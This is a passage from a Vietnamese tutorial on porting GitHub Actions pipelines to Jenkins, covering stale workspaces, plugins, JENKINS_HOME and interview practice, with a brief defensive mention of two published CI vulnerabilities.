<p>Bản gốc gộp theo nhánh (<code>group: ci-&#36;{{ github.ref }}</code>). Bên Jenkins có hai trường hợp:</p>
<table>
<thead><tr><th>Loại job</th><th>disableConcurrentBuilds() chặn theo</th><th>So với bản gốc</th></tr></thead>
<tbody>
<tr><td>Multibranch Pipeline (mỗi nhánh là một job riêng)</td><td>Từng nhánh. Hai nhánh khác nhau vẫn chạy song song.</td><td>Cũng theo nhánh.</td></tr>
<tr><td>Một job thường build nhiều nhánh, hoặc nhận tham số chọn nhánh</td><td>Cả job. Nhánh B phải chờ nhánh A.</td><td>Chặt hơn bản gốc.</td></tr>
</tbody>
</table>
<p>Cách chờ cũng khác. Giả sử run #1 đang chạy, rồi có thêm yêu cầu #2 và #3 cùng nhóm:</p>
<ul>
<li><strong>GitHub Actions, không đặt <code>queue</code>:</strong> mỗi nhóm chỉ giữ một run chờ. #3 tới thì #2 đang chờ bị huỷ, #3 thế chỗ.</li>
<li><strong>Jenkins, mặc định:</strong> build bị chặn nằm chờ trong hàng đợi, yêu cầu mới không huỷ nó. Nếu #2 và #3 khác tham số (ví dụ hai nhánh), cả hai cùng xếp hàng và lần lượt chạy. Nếu không có tham số hoặc tham số giống hệt, hàng đợi gộp #3 vào mục #2 đang chờ, nên chỉ có thêm một build.</li>
</ul>

<h3>job ↔ stage: cặp giống nhất và nguy hiểm nhất</h3>
<p>Trong GitHub Actions, ranh giới job là ranh giới máy. Trong bản Jenkins trên, <code>agent</code> khai ở đầu pipeline, nên cả ba stage chạy trong <strong>cùng một workspace</strong>. Tệp stage trước tạo ra, stage sau thấy luôn.</p>
<p>Điều ít người ngờ hơn: workspace không chỉ sống giữa các stage. Theo Glossary của Jenkins, workspace thường <strong>được để nguyên sau khi build xong</strong>, trừ khi controller có chính sách dọn. Build ngày mai trên cùng agent có thể gặp lại tệp của hôm nay.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Build #1</div><div class="lz-nsub">Checkout, dựng ra dist/, test xanh. dist/ ở lại.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Commit mới đổi tên một tệp nguồn</div><div class="lz-nsub">Người sửa quên đổi đường dẫn trong test.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Build #2 trên workspace cũ</div><div class="lz-nsub">Tệp cũ trong dist/ vẫn còn, test đọc tệp cũ và xanh. Mã mới thật ra đã hỏng.</div></div></div>
</div>
<p>Đừng tin lời, hãy xem. Script <code>02-workspace.sh</code> dựng đúng tình huống đó bằng Git thật và Node thật. Nó <em>không phải Jenkins</em>: một thư mục được giữ lại đóng vai workspace của agent.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Agent giữ lại thư mục làm việc giữa hai build thì chuyện gì xảy ra?
set -euo pipefail
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
export GIT_AUTHOR_NAME=demo GIT_AUTHOR_EMAIL=demo@example.invalid
export GIT_COMMITTER_NAME=demo GIT_COMMITTER_EMAIL=demo@example.invalid

goc="$(mktemp -d "$PWD/tam-ws.XXXXXX")"
trap 'rm -rf "$goc"' EXIT

git init -q -b main "$goc/kho"
cd "$goc/kho"
mkdir src
echo 'export const gia = () =&gt; 50000;' &gt; src/gia.mjs
cat &gt; kiem.test.mjs &lt;&lt;'JS'
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { gia } from './dist/gia.mjs';
test('gia phong', () =&gt; assert.equal(gia(), 50000));
JS
printf 'dist/&#92;n' &gt; .gitignore
printf 'mkdir -p dist&#92;ncp src/*.mjs dist/&#92;n' &gt; build.sh
git add . &amp;&amp; git commit -qm "commit 1"

chay() { # $1 = tên lượt; chạy trong thư mục hiện tại
  sh build.sh
  if node --test kiem.test.mjs &gt; ket-qua.log 2&gt;&amp;1; then
    echo "$1 -&gt; XANH"
  else
    echo "$1 -&gt; ĐỎ ($(grep -o 'ERR_MODULE_NOT_FOUND' ket-qua.log | head -n 1))"
  fi
}
cap_nhat() { git fetch -q origin &amp;&amp; git checkout -qf origin/main; }

git clone -q "$goc/kho" "$goc/agent-ws"
cd "$goc/agent-ws"
chay "build 1, thư mục mới"

# commit 2: đổi tên tệp nguồn nhưng quên sửa test
cd "$goc/kho"
git mv src/gia.mjs src/tinh-gia.mjs
git commit -qm "commit 2: doi ten tep"

cd "$goc/agent-ws"
cap_nhat
chay "build 2, dùng lại thư mục cũ"
echo "  trong dist/ có: $(cd dist &amp;&amp; echo *)"

git clone -q "$goc/kho" "$goc/may-moi"
cd "$goc/may-moi"
chay "build 2, máy mới tinh"

cd "$goc/agent-ws"
git clean -qfdx
chay "build 2, thư mục cũ + git clean"</code></pre>
<p>Đứng trong <code>b11</code>, chạy <code>chmod +x 02-workspace.sh &amp;&amp; ./02-workspace.sh</code> (Windows: dùng WSL). Script tự xoá thư mục tạm khi xong. Output:</p>
<div class="out">build 1, thư mục mới -&gt; XANH
build 2, dùng lại thư mục cũ -&gt; XANH
  trong dist/ có: gia.mjs tinh-gia.mjs
build 2, máy mới tinh -&gt; ĐỎ (ERR_MODULE_NOT_FOUND)
build 2, thư mục cũ + git clean -&gt; ĐỎ (ERR_MODULE_NOT_FOUND)</div>
<p>Cùng một commit, hai kết quả. Dòng thứ ba cho thấy thủ phạm: <code>gia.mjs</code> là xác của build trước. <code>dist/</code> nằm trong <code>.gitignore</code>, nên lệnh checkout thông thường không đụng tới nó. <code>git clean -fdx</code> xoá mọi thứ Git không theo dõi, kể cả tệp bị bỏ qua. Plugin Git cũng có tuỳ chọn "Clean before checkout" làm việc tương tự. Nếu không cần giữ gì, có thể xoá cả thư mục bằng bước <code>deleteDir()</code> rồi lấy mã lại.</p>
<p>Thứ tự ở đây rất quan trọng. Declarative tự checkout <em>trước</em> mọi <code>steps</code>, nên muốn xoá trước khi lấy mã, bạn phải tắt lần checkout tự động bằng <code>options { skipDefaultCheckout() }</code>, rồi tự gọi <code>checkout scm</code> (lấy mã theo đúng cấu hình Git của job):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    skipDefaultCheckout()   <span class="tok-comment">// tắt checkout tự động; giữ cả các option cũ</span>
  }
  stages {
    stage('Clean') {
      steps {
        deleteDir()         <span class="tok-comment">// 1. xoá thư mục hiện tại (workspace)</span>
        checkout scm        <span class="tok-comment">// 2. rồi mới lấy mã</span>
      }
    }
    <span class="tok-comment">// stage Test, Smoke và post như cũ</span>
  }
}</code></pre>
<p>(Đoạn này không chạy trong bài. <code>checkout scm</code> cần job đọc Jenkinsfile từ Git, như job của lab 0.1; ô "Pipeline script" dán tay không dùng được.)</p>
<div class="callout danger"><p><strong>Đừng đặt <code>deleteDir()</code> sau lần checkout mặc định.</strong> Nếu bạn chỉ thay <code>sh 'git clean -fdx'</code> trong stage Clean bằng <code>deleteDir()</code> mà không có <code>skipDefaultCheckout()</code>, mã vừa lấy về bị xoá sạch, và stage Test sẽ báo không tìm thấy <code>./ci/test.sh</code>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Jenkins xanh mà, máy anh khác lỗi thôi".</strong> Build xanh trên workspace cũ không chứng minh repo dựng được từ con số không. Cách tránh: dọn workspace ở đầu hoặc cuối pipeline, hoặc dùng agent dùng một lần. Cái giá là build chậm hơn vì phải tải lại, nên cache (bộ đệm) phải được thiết kế rõ ràng thay vì trông vào rác còn sót.</p></div>
<p>Chiều ngược lại cũng cần nhớ. Khi khai <code>agent</code> riêng cho từng stage, hai stage có thể rơi vào hai máy và tệp không tự đi theo. Lúc đó có <code>stash</code>/<code>unstash</code>: cất vài tệp để lấy lại ở node khác <em>trong cùng lần chạy</em>. Tài liệu bước này nói nó dành cho tệp nhỏ, và mặc định bỏ đi khi lần chạy kết thúc. Còn <code>archiveArtifacts</code> lưu tệp lên controller để người tải về sau. Một action <code>upload-artifact</code> bên GitHub làm cả hai vai, nên khi port phải hỏi: tệp này cho <em>stage sau</em> hay cho <em>con người</em>?</p>
<p>Runner tự host của GitHub cũng giữ lại rác giữa các job; bạn đã thấy phép đo ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3</a>. Nói cách khác, agent Jenkins cố định giống runner tự host hơn là giống runner do GitHub cấp.</p>

<h3>Chạy thử từng bước 2: nhìn workspace sống sót trên Jenkins của bạn</h3>
<p>Dùng lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>. Tạo job mới kiểu Pipeline tên <code>jgc-dau-vet</code>, ô Definition chọn "Pipeline script", dán đoạn sau, rồi bấm Build Now hai lần.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Ghi dau vet') {
      steps {
        sh 'echo "build $BUILD_NUMBER" &gt;&gt; dau-vet.txt'
        sh 'cat dau-vet.txt'
        sh 'pwd'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> log của build thứ nhất có một dòng "build 1". Log của build thứ hai có hai dòng, "build 1" và "build 2", vì tệp cũ vẫn nằm trong workspace. <code>pwd</code> in một đường dẫn nằm trên agent, không phải trong repo trên máy bạn. <strong>Đạt khi:</strong> bạn thấy hai dòng; sau đó thêm bước <code>deleteDir()</code> vào đầu <code>steps</code>, chạy lại và chỉ còn một dòng.</p></div>

<h3>Không có marketplace action, mà có plugin</h3>
<p>Bên GitHub, bạn cần gì thì gõ <code>uses:</code> trong chính workflow. Mỗi workflow tự chọn phiên bản, mã của action chạy trên runner của job đó. <em>Marketplace</em> là chợ các action dựng sẵn.</p>
<p><strong>Plugin</strong> (phần cắm thêm) của Jenkins giống phụ tùng độ xe cho cả hãng. Nó được cài vào <strong>controller</strong>, controller nạp nó, và mọi job dùng chung một bản. Trong Jenkinsfile không có dòng nào nói "cài plugin X".</p>
<table>
<thead><tr><th></th><th>Action của GitHub</th><th>Plugin của Jenkins</th></tr></thead>
<tbody>
<tr><td>Ai thêm</td><td>Người viết workflow</td><td>Quản trị viên Jenkins</td></tr>
<tr><td>Phạm vi</td><td>Workflow gọi nó</td><td>Cả controller, mọi đội</td></tr>
<tr><td>Phiên bản</td><td>Ghi trong tệp (<code>@v4</code>, hoặc SHA)</td><td>Một bản đang cài cho tất cả</td></tr>
<tr><td>Nâng cấp hỏng thì</td><td>Hỏng workflow đã đổi</td><td>Có thể hỏng nhiều job cùng lúc</td></tr>
<tr><td>Phụ thuộc</td><td>Tự nằm trong action</td><td>Plugin kéo theo plugin khác</td></tr>
</tbody>
</table>
<p>Vì vậy, một <code>Jenkinsfile</code> chạy ở công ty này có thể đỏ ngay dòng đầu ở máy khác: thiếu plugin, thiếu nhãn, thiếu credential. Chương trình <code>03-muon-controller.mjs</code> liệt kê những thứ một tệp "mượn" từ controller. Thử nó trên một tệp kiểu thừa kế, <code>Jenkinsfile.ke-thua</code>:</p>
<pre><code class="language-text">@Library('cong-ty-ci@v2') _

pipeline {
  agent { label 'linux &amp;&amp; node22' }
  options {
    timestamps()
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh 'npm test'
      }
      post {
        always {
          junit 'bao-cao/*.xml'
        }
      }
    }
    stage('Deploy') {
      when { branch 'main' }
      steps {
        input message: 'Deploy production?'
        withCredentials([string(credentialsId: 'labflow-api-token', variable: 'API_TOKEN')]) {
          sshagent(credentials: ['labflow-vps-key']) {
            sh './ci/deploy.sh'
          }
        }
      }
    }
  }
  post {
    cleanup {
      cleanWs()
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Cẩn thận với <code>when { branch 'main' }</code>:</strong> điều kiện <code>branch</code> chỉ có tác dụng trong Multibranch Pipeline, nơi Jenkins đặt <code>BRANCH_NAME</code> (xem đoạn về biến có sẵn ở trên). Ở job Pipeline thường như trong lab, stage Deploy bị bỏ qua dù bạn đang build <code>main</code>.</p></div>
<pre><code class="language-javascript">// Jenkinsfile "mượn" gì từ controller? Quét bằng mẫu chữ, KHÔNG phải bộ đọc Groovy.
import fs from 'node:fs';

console.log('QUÉT TĨNH MINH HOẠ (không chạy Jenkins) — chỉ biết các bước có trong bảng dưới');
const ma = fs.readFileSync(new URL('./Jenkinsfile.ke-thua', import.meta.url), 'utf8');
const lay = (re) =&gt; [...new Set([...ma.matchAll(re)].map((m) =&gt; m[1]))];
const in1 = (nhom, ds) =&gt; console.log(&#96;&#36;{nhom.padEnd(18)}&#36;{ds.join(', ') || '(không thấy)'}&#96;);

in1('shared library', lay(/@Library&#92;('([^']+)'&#92;)/g));
in1('label của agent', lay(/label '([^']+)'/g));
in1('credential ID', [...lay(/credentialsId: '([^']+)'/g), ...lay(/credentials: &#92;['([^']+)'&#92;]/g)]);

// Bước -&gt; plugin cung cấp, theo jenkins.io/doc/pipeline/steps/
const bang = {
  sh: 'Pipeline: Nodes and Processes',
  junit: 'JUnit',
  input: 'Pipeline: Input Step',
  withCredentials: 'Credentials Binding',
  sshagent: 'SSH Agent',
  timestamps: 'Timestamper',
  cleanWs: 'Workspace Cleanup',
  archiveArtifacts: 'Jenkins Core (có sẵn, không phải plugin)',
};
console.log('bước -&gt; nơi cung cấp:');
for (const [buoc, noi] of Object.entries(bang)) {
  if (new RegExp(&#96;^&#92;&#92;s*&#36;{buoc}&#92;&#92;b&#96;, 'm').test(ma)) console.log(&#96;  &#36;{buoc.padEnd(17)}&#36;{noi}&#96;);
}</code></pre>
<div class="out">QUÉT TĨNH MINH HOẠ (không chạy Jenkins) — chỉ biết các bước có trong bảng dưới
shared library    cong-ty-ci@v2
label của agent   linux &amp;&amp; node22
credential ID     labflow-api-token, labflow-vps-key
bước -&gt; nơi cung cấp:
  sh               Pipeline: Nodes and Processes
  junit            JUnit
  input            Pipeline: Input Step
  withCredentials  Credentials Binding
  sshagent         SSH Agent
  timestamps       Timestamper
  cleanWs          Workspace Cleanup</div>
<p>Bảy bước trong bảng đến từ bảy plugin khác nhau, cộng một shared library (thư viện pipeline dùng chung), một nhãn kép và hai credential ID. Không thứ nào được định nghĩa trong repo này. Công cụ chỉ dò bằng mẫu chữ: bước lạ nó không biết sẽ bị bỏ sót, nên đừng dùng nó làm bằng chứng "đủ rồi".</p>
<p>Một chi tiết đáng để ý trong tệp đó: <code>input</code> là bước chờ người bấm duyệt. Nó nằm trong <code>steps</code> sau khi agent đã được cấp, nên trong lúc chờ, suất chạy vẫn bị chiếm. Cách đặt cổng duyệt cho đúng sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-9-2-sang-jenkins">bài 9.2</a>.</p>
<p>Muốn plugin không bị cài tay, ảnh Docker chính thức có công cụ <code>jenkins-plugin-cli</code>. Bạn ghi danh sách vào <code>plugins.txt</code> (mỗi dòng <code>tên:phiên-bản</code>) rồi dựng ảnh của riêng mình:</p>
<pre><code class="language-text">FROM jenkins/jenkins:2.580.3-jdk21
COPY --chown=jenkins:jenkins plugins.txt /usr/share/jenkins/ref/plugins.txt
RUN jenkins-plugin-cli -f /usr/share/jenkins/ref/plugins.txt</code></pre>
<p>(Đoạn này không chạy trong bài — cần Docker. Số phiên bản từng plugin bạn lấy trên plugins.jenkins.io tại thời điểm làm, đừng chép từ trí nhớ.) Quản lý plugin sâu hơn sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">bài 5.3</a>, thư viện dùng chung ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">bài 5.1</a>.</p>

<h3>Góc kẻ xấu: mã người khác chạy ở đâu</h3>
<p>Cả hai nền đều chạy mã người khác viết. Khác nhau ở chỗ mã đó đứng đâu.</p>
<p>Phía GitHub: tháng 3/2025, action phổ biến <code>tj-actions/changed-files</code> bị chèn mã độc làm lộ bí mật trong log CI (CVE-2025-30066). Các tag cũ bị trỏ lại sang commit độc, nên <code>@v…</code> không bảo vệ được; ghim theo SHA mới giữ được bản đã soát.</p>
<p>Phía Jenkins: mọi thứ quan trọng dồn về controller. Lỗ hổng CVE-2024-23897 trong CLI (giao diện dòng lệnh) có sẵn của Jenkins, công bố ngày 24/01/2024, cho phép đọc tệp tuỳ ý trên controller và có thể dẫn tới chạy mã từ xa. Đây là lỗi của lõi, không phải của một plugin cài thêm. Plugin làm tăng thêm lượng mã nằm trong cùng chỗ đó.</p>
<p>Cách phòng: dùng bản LTS (hỗ trợ dài) và theo dõi trang Security Advisories, cài ít plugin nhất có thể, gỡ thứ không dùng (cấu hình của plugin đã gỡ vẫn còn lại, và plugin chỉ ngừng hẳn sau khi controller khởi động lại), và không cho build chạy trên built-in node. Tài liệu Jenkins ghi rõ: build chạy ở đó truy cập được hệ tệp của controller ngang với chính tiến trình Jenkins.</p>

<h3>Trạng thái nằm trên controller: JENKINS_HOME</h3>
<p>Đây là khác biệt lớn nhất về vận hành. Với GitHub Actions trên GitHub.com, xoá máy tính của bạn thì không mất gì: workflow ở trong repo, secrets và lịch sử run do GitHub giữ. Với Jenkins, <strong>JENKINS_HOME</strong> (thư mục dữ liệu của controller; trong ảnh Docker là <code>/var/jenkins_home</code>) là cuốn sổ và cái két của tổng đài. Mất nó là mất nhiều thứ mà repo không có.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Trong Git</span><span class="lz-v">Mã nguồn, Jenkinsfile, script ci/. Clone lại là có.</span></div>
<div class="lz-layer"><span class="lz-k">Trong JENKINS_HOME</span><span class="lz-v">Cấu hình hệ thống, cấu hình job, lịch sử build, artifact đã lưu, plugin đã cài, credential đã mã hoá.</span></div>
<div class="lz-layer"><span class="lz-k">Trên agent</span><span class="lz-v">Workspace và công cụ đã cài tay. Tiện nhưng không được coi là nguồn gốc.</span></div>
</div>
<p>Xem tận mắt trên lab của bạn:</p>
<pre><code class="language-bash">cd jgc-lab/lab
docker compose exec jenkins ls /var/jenkins_home
docker compose exec jenkins ls /var/jenkins_home/jobs
docker compose exec jenkins ls /var/jenkins_home/plugins</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không được dùng Docker) — trên máy bạn, cần thấy:</strong> lệnh đầu liệt kê, trong số nhiều mục, <code>config.xml</code>, <code>jobs</code> và <code>plugins</code>; lệnh thứ hai có thư mục trùng tên các job bạn đã tạo; lệnh cuối có các tệp plugin đuôi <code>.jpi</code> hoặc <code>.hpi</code>. <strong>Đạt khi:</strong> bạn tìm được thư mục của job <code>jgc-dau-vet</code>. Đừng mở hay in nội dung thư mục <code>secrets</code>.</p></div>
<p>Hệ quả: Jenkins cần được sao lưu và diễn tập phục hồi. Tài liệu sao lưu còn dặn <em>không bao giờ</em> để tệp <code>master.key</code> (khoá gốc dùng giải mã bí mật) chung gói sao lưu. Từng thư mục chứa gì, nên chép phần nào: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>. Còn đưa cấu hình trở lại thành mã bằng JCasC (Configuration as Code — cấu hình bằng tệp): <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">bài 5.2</a>.</p>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu push mà không có build nào?</strong> Có Jenkinsfile trong repo chưa đủ. Kiểm tra job đã tạo chưa, trỏ đúng nhánh và đúng đường dẫn chưa, tín hiệu từ Git có tới được controller không. Controller chạy ở <code>127.0.0.1</code> như lab thì GitLab.com không gọi vào được.</li>
<li><strong>Nếu build đứng mãi ở hàng đợi?</strong> Đọc dòng lý do chờ, rồi so nhãn trong <code>agent</code> với nhãn của các node đang online.</li>
<li><strong>Nếu lỗi "No such DSL method"?</strong> Jenkins không biết tên bước đó. Thường là thiếu plugin hoặc thiếu shared library, đôi khi chỉ là gõ sai tên.</li>
<li><strong>Nếu hai stage cùng ghi một tệp khi chạy <code>parallel</code> trong một workspace?</strong> Chúng giẫm lên nhau. Bên GitHub hai job không thể làm thế vì ở hai máy.</li>
</ul>

<h3>cuongthai.com: khi nào chưa cần Jenkins</h3>
<p>cuongthai.com là một VPS chạy Docker Compose. GitHub Actions chỉ chạy lint (soát lỗi viết mã) và typecheck (kiểm kiểu), ảnh được dựng ở máy nhà, và deploy bằng script chạy tay. Chuyển sang Jenkins lúc này nghĩa là thêm một máy chủ phải vá, sao lưu và canh đĩa, trong khi chưa có đội nào cần dùng chung nó. Giữ nguyên là hợp lý.</p>
<p>Jenkins đáng cân nhắc khi: khách hàng yêu cầu, mã không được rời mạng nội bộ, cần build trên máy đặc biệt, hoặc nhiều đội cần một chỗ chạy chung do công ty tự quản. Bài học "workspace cũ" thì áp được ngay: máy nhà dựng ảnh cũng là một máy giữ lại trạng thái giữa các lần build. cuongthai.com từng chạy một bản build dở thiếu route (02/07/2026) và từ đó có cửa kiểm sau deploy; sự cố đó không phải do Jenkins, nhưng nhắc rằng "dựng xong" chưa đủ để tin.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>Jenkinsfile</code> nằm trong repo và được review như mã. Lệnh dài nằm trong script, tệp pipeline chỉ gọi.</li>
<li>Thường có người hoặc đội quản controller. Muốn thêm plugin thì gửi yêu cầu, không tự cài trên hệ thống chung.</li>
<li>Build không chạy trên controller. Agent được dọn hoặc dùng một lần.</li>
<li>Intern hay được giao: "sửa pipeline đỏ", "port job này sang Jenkinsfile". Việc nên làm trước: lập bảng KHỚP / ĐỔI / TỰ LO như demo 1, rồi hỏi người hướng dẫn về các dòng TỰ LO.</li>
<li>Khi port, chạy song song hai pipeline một thời gian và so kết quả, chưa tắt cái cũ ngay. Bản mới chưa được deploy production trong lúc so.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (intern/fresher) "Runner của GitHub Actions tương ứng với gì trong Jenkins?"</strong><br>Trả lời mẫu: "Gần nhất là agent. Controller điều phối, agent chạy việc, mỗi agent có một số executor, và pipeline chọn agent bằng label." Hỏi tiếp: "Vậy khác nhau ở đâu?" — runner do GitHub cấp là máy mới, agent cố định giữ lại trạng thái. Lỗi hay gặp: nói controller là runner.</p>
<p><strong>2. (fresher) "Một job GitHub Actions và một stage Jenkins có giống nhau không?"</strong><br>Trả lời mẫu: "Không hẳn. Job có runner riêng và các job mặc định song song. Stage chạy lần lượt và, khi agent khai ở đầu pipeline, dùng chung workspace." Hỏi tiếp: "Muốn hai stage chạy hai máy thì tệp đi bằng gì?" — <code>stash</code>/<code>unstash</code> cho tệp nhỏ, kho artifact cho tệp lớn. Lỗi hay gặp: bảo <code>archiveArtifacts</code> là cách chuyển tệp giữa stage.</p>
<p><strong>3. (1–2 năm) "Pipeline xanh trên Jenkins nhưng đỏ khi dựng trên máy mới. Bạn nghi gì?"</strong><br>Trả lời mẫu: "Trạng thái còn sót trên agent: workspace cũ, công cụ cài tay, cache. Tôi dọn workspace rồi dựng lại trên agent sạch để tái hiện, so phiên bản công cụ." Hỏi tiếp: "Dọn hết thì build chậm, làm sao?" — cache phụ thuộc có khoá theo lockfile (tệp khoá phiên bản thư viện), tách khỏi workspace. Lỗi hay gặp: chạy lại cho tới khi xanh.</p>
<p><strong>4. (3+ năm) "Chuyển vài chục workflow sang Jenkins, bạn lập kế hoạch thế nào?"</strong><br>Trả lời mẫu: "Kiểm kê sự kiện, secrets, action đang dùng; phân nhóm khớp, đổi, tự lo; gom phần lặp vào shared library; chốt danh sách plugin tối thiểu có ghim phiên bản; chạy song song, so kết quả, chuyển dần." Hỏi tiếp: "Rủi ro lớn nhất?" — controller thành điểm hỏng chung và nơi giữ mọi bí mật. Lỗi hay gặp: chỉ nói về đổi cú pháp.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 01-doi-chieu.mjs</code>. Chép các dòng <code>TU_LO</code> ra giấy, mỗi dòng viết một câu bạn sẽ làm gì bên Jenkins.</li>
<li>Thêm vào job <code>test</code> trong <code>ci.yml</code> một bước <code>uses: actions/cache@v4</code> (kèm <code>with:</code> gồm <code>path: ~/.npm</code> và <code>key: npm-lab</code>), chạy lại.</li>
<li>Chạy <code>./02-workspace.sh</code>. Sau đó tự trả lời: dòng nào trong script đóng vai "build trước để lại rác"?</li>
<li>Thêm dòng <code>archiveArtifacts 'bao-cao/*.xml'</code> ngay dưới dòng <code>junit</code> trong <code>Jenkinsfile.ke-thua</code>, chạy lại <code>node 03-muon-controller.mjs</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 2 in thêm một dòng <code>TU_LO</code> chứa <code>actions/cache@v4</code>; bước 3 có hai dòng XANH đầu và hai dòng ĐỎ cuối; bước 4 có thêm dòng <code>archiveArtifacts</code> ghi "Jenkins Core".</p>
<p><strong>Đáp án gợi ý (tự làm xong mới đọc):</strong></p>
<ul>
<li><strong>Bước 1:</strong> <code>permissions</code> → giới hạn quyền của credential hoặc token Git mà job dùng (ở đây chỉ cần đọc repo). <code>setup-node</code> (hiện hai lần, mỗi job một lần) → cài sẵn Node 22 trên agent, hoặc dùng agent docker <code>node:22</code>.</li>
<li><strong>Bước 3:</strong> lượt <code>chay "build 1, thư mục mới"</code> chạy <code>sh build.sh</code> và tạo <code>dist/gia.mjs</code>. Tệp này còn lại cho build 2, nên test vẫn đọc được dù nguồn đã đổi tên.</li>
</ul></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller (bộ điều khiển)</span><span class="v">Tiến trình trung tâm giữ cấu hình, nạp plugin, điều phối việc.</span></div>
<div class="kv"><span class="k">Agent (máy làm việc)</span><span class="v">Máy hoặc container nối vào controller để chạy việc.</span></div>
<div class="kv"><span class="k">Workspace (thư mục làm việc)</span><span class="v">Thư mục trên node nơi build chạy; thường còn lại sau build.</span></div>
<div class="kv"><span class="k">Stage (chặng)</span><span class="v">Một phần riêng biệt của pipeline, ví dụ Test hay Deploy.</span></div>
<div class="kv"><span class="k">Plugin (phần cắm thêm)</span><span class="v">Mở rộng chức năng Jenkins, cài trên controller cho mọi job.</span></div>
<div class="kv"><span class="k">JENKINS_HOME (thư mục dữ liệu)</span><span class="v">Nơi controller lưu cấu hình, lịch sử, plugin và bí mật đã mã hoá.</span></div>
<div class="kv"><span class="k">Port (chuyển nền)</span><span class="v">Viết lại pipeline sang công cụ khác mà giữ hành vi.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>"Job" của Jenkins là mục cấu hình lớn, gần với workflow hơn là job của GitHub; một lần chạy gọi là build.</li>
<li>runner ↔ agent, <code>runs-on</code> ↔ label, job ↔ stage, nhưng stage không tự có máy mới.</li>
<li>Workspace thường còn lại giữa các build, có thể làm build xanh giả; dọn nó một cách có chủ đích.</li>
<li>Action được chọn trong từng workflow; plugin được cài trên controller và dùng chung cho tất cả.</li>
<li>JENKINS_HOME giữ trạng thái mà Git không có, nên Jenkins phải được sao lưu, vá và canh.</li>
<li>Port tốt bắt đầu bằng kiểm kê: khớp, đổi nghĩa, tự lo.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Job, build, node, executor, workspace theo đúng định nghĩa của Jenkins.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, options, post, input và các chỉ thị khác.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-basic-steps/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Basic Steps</span><span class="lc-sub">stash, unstash, deleteDir và giới hạn của chúng.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Nodes and Processes</span><span class="lc-sub">Bước sh chạy shell của bạn thế nào.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/multibranch/" target="_blank" rel="noopener">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Multibranch Pipeline</span><span class="lc-sub">Tự phát hiện nhánh và BRANCH_NAME.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/git/" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">Git plugin</span><span class="lc-sub">GIT_COMMIT và tuỳ chọn dọn trước checkout.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/plugins/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Managing Plugins</span><span class="lc-sub">Cài, phụ thuộc, gỡ plugin.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">jenkinsci/docker</span><span class="lc-sub">Ảnh chính thức và jenkins-plugin-cli.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up</span><span class="lc-sub">JENKINS_HOME có gì và cần giữ gì.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
